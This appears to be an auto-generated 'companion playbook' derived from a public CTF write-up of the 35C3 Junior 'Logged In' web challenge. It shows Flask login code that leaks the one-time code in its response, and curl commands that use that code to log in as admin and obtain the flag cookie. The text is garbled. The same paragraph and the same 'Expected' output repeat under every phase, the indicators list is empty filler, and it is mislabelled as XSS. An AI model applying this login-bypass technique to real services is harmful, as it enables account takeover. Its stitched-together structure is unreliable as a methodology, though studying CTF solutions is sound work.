# Logged In

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-AE107FD5BB7EF57C`
> Repository: Dvd848/CTFs
> Original path: 2018_35C3_Junior/Logged_In.md
> Source: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2018_35C3_Junior/Logged_In.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** 2018 35 C 3 Junior
**Difficulty:** 

## Description

Phew, we totally did not set up our mail server yet. This is bad news since nobody can get into their accounts at the moment... It'll be in our next sprint. Until then, since you cannot login: enjoy our totally finished software without account.

## Concept

Phew, we totally did not set up our mail server yet. This is bad news since nobody can get into their accounts at the moment... It'll be in our next sprint. Until then, since you cannot login: enjoy our totally finished software without account.

## Objective

Reproduce the documented solution for Logged In and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Solution:
- Solution: (command 2)
- Solution: (command 3)

## Tools

curl, python

## Phases

### exploitation: Solution:

This is a "Wee" challenge - see basic explanation here. Clicking the "Login" button pops up a login box, where the user is requested to enter an email or username. If we try to enter "admin", a request gets sent to /api/login and the logic box now requests: "We have sent you an email with a magic code! Please enter it below". Let's check what happens in the server side: As expected, the mail service does not work yet, and the required code is returned to the user in the response: If we try this

```python
@app.route("/api/login", methods=["POST"])
def login():
    print("Logging in?")
    # TODO Send Mail
    json = request.get_json(force=True)
    login = json["email"].strip()
    try:
        userid, name, email = query_db("SELECT id, name, email FROM users WHERE email=? OR name=?", (login, login))
    except Exception as ex:
        raise Exception("UserDoesNotExist")
    return get_code(name)
```

**Expected:** root@kali:/media/sf_CTFs/35c3ctf/Logged_In# curl 'http://{target_ip}/api/verify' -H 'Content-Type: application/json; charset=UTF-8' --data-binary '{"code":"lrsrge"}' -i && echo
HTTP/1.1 200 OK
Server: nginx/1.15.8
Date: Tue, 01 Jan 2019 19:57:30 GMT
Content-Type: text/html; charset=utf-8
Content-Length: 0
Connection: keep-alive
Set-Cookie: token=<REDACTED_SECRET>; Expires=Sun, 19-Jan-2087 23:11:37 GMT; Max-Age=2147483647; Path=/
Set-Cookie: name=admin; Expires=Sun, 19-Jan-2087 23:11:37 GMT; Max-Age=2147483647; Path=/
Set-Cookie: logged_in=35C3_LOG_ME_IN_LIKE_ONE_OF_YOUR_FRENCH_GIRLS; Path=/
X-Frame-Options: SAMEORIGIN
X-Xss-Protection: 1; mode=block
X-Content-Type-Options: nosniff
Content-Security-Policy: script-src 'self' 'unsafe-inline';
Referrer-Policy: no-referrer-when-downgrade
Feature-Policy: geolocation 'self'; midi 'self'; sync-xhr 'self'; microphone 'self'; camera 'self'; magnetometer 'self'; gyroscope 'self'; speaker 'self'; fullscreen *; payment 'self';

### exploitation: Solution: (command 2)

This is a "Wee" challenge - see basic explanation here. Clicking the "Login" button pops up a login box, where the user is requested to enter an email or username. If we try to enter "admin", a request gets sent to /api/login and the logic box now requests: "We have sent you an email with a magic code! Please enter it below". Let's check what happens in the server side: As expected, the mail service does not work yet, and the required code is returned to the user in the response: If we try this

```bash
root@kali:/media/sf_CTFs/35c3ctf/Logged_In# curl 'http://{target_ip}/api/login' -H 'Content-Type: application/json; charset=UTF-8' --data-binary '{"email":"admin"}' && echo
lrsrge
```

**Expected:** root@kali:/media/sf_CTFs/35c3ctf/Logged_In# curl 'http://{target_ip}/api/verify' -H 'Content-Type: application/json; charset=UTF-8' --data-binary '{"code":"lrsrge"}' -i && echo
HTTP/1.1 200 OK
Server: nginx/1.15.8
Date: Tue, 01 Jan 2019 19:57:30 GMT
Content-Type: text/html; charset=utf-8
Content-Length: 0
Connection: keep-alive
Set-Cookie: token=<REDACTED_SECRET>; Expires=Sun, 19-Jan-2087 23:11:37 GMT; Max-Age=2147483647; Path=/
Set-Cookie: name=admin; Expires=Sun, 19-Jan-2087 23:11:37 GMT; Max-Age=2147483647; Path=/
Set-Cookie: logged_in=35C3_LOG_ME_IN_LIKE_ONE_OF_YOUR_FRENCH_GIRLS; Path=/
X-Frame-Options: SAMEORIGIN
X-Xss-Protection: 1; mode=block
X-Content-Type-Options: nosniff
Content-Security-Policy: script-src 'self' 'unsafe-inline';
Referrer-Policy: no-referrer-when-downgrade
Feature-Policy: geolocation 'self'; midi 'self'; sync-xhr 'self'; microphone 'self'; camera 'self'; magnetometer 'self'; gyroscope 'self'; speaker 'self'; fullscreen *; payment 'self';

### exploitation: Solution: (command 3)

This is a "Wee" challenge - see basic explanation here. Clicking the "Login" button pops up a login box, where the user is requested to enter an email or username. If we try to enter "admin", a request gets sent to /api/login and the logic box now requests: "We have sent you an email with a magic code! Please enter it below". Let's check what happens in the server side: As expected, the mail service does not work yet, and the required code is returned to the user in the response: If we try this

```python
@app.route("/api/verify", methods=["POST"])
def verify():
    code = request.get_json(force=True)["code"].strip()
    if not code:
        raise Exception("CouldNotVerifyCode")
    userid, = query_db("SELECT userId FROM userCodes WHERE code=?", code)
    db = get_db()
    c = db.cursor()
    c.execute("DELETE FROM userCodes WHERE userId=?", (userid,))
    token = <REDACTED_SECRET>
    c.execute("INSERT INTO userTokens (userId, token) values(?,?)", (userid, token))
    db.commit()
    name, = query_db("SELECT name FROM users WHERE id=?", (userid,))
    resp = make_response()
    resp.set_cookie("token", token, max_age=2 ** 31 - 1)
    resp.set_cookie("name", name, max_age=2 ** 31 - 1)
    resp.set_cookie("logged_in", LOGGED_IN)
    return resp
```

**Expected:** root@kali:/media/sf_CTFs/35c3ctf/Logged_In# curl 'http://{target_ip}/api/verify' -H 'Content-Type: application/json; charset=UTF-8' --data-binary '{"code":"lrsrge"}' -i && echo
HTTP/1.1 200 OK
Server: nginx/1.15.8
Date: Tue, 01 Jan 2019 19:57:30 GMT
Content-Type: text/html; charset=utf-8
Content-Length: 0
Connection: keep-alive
Set-Cookie: token=<REDACTED_SECRET>; Expires=Sun, 19-Jan-2087 23:11:37 GMT; Max-Age=2147483647; Path=/
Set-Cookie: name=admin; Expires=Sun, 19-Jan-2087 23:11:37 GMT; Max-Age=2147483647; Path=/
Set-Cookie: logged_in=35C3_LOG_ME_IN_LIKE_ONE_OF_YOUR_FRENCH_GIRLS; Path=/
X-Frame-Options: SAMEORIGIN
X-Xss-Protection: 1; mode=block
X-Content-Type-Options: nosniff
Content-Security-Policy: script-src 'self' 'unsafe-inline';
Referrer-Policy: no-referrer-when-downgrade
Feature-Policy: geolocation 'self'; midi 'self'; sync-xhr 'self'; microphone 'self'; camera 'self'; magnetometer 'self'; gyroscope 'self'; speaker 'self'; fullscreen *; payment 'self';

## Source

- Repository: `Dvd848/CTFs`
- Path: `2018_35C3_Junior/Logged_In.md`
- Commit: `eaad41f2cb9679fd9be8ce6ab36018ec48008228`
- URL: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2018_35C3_Junior/Logged_In.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
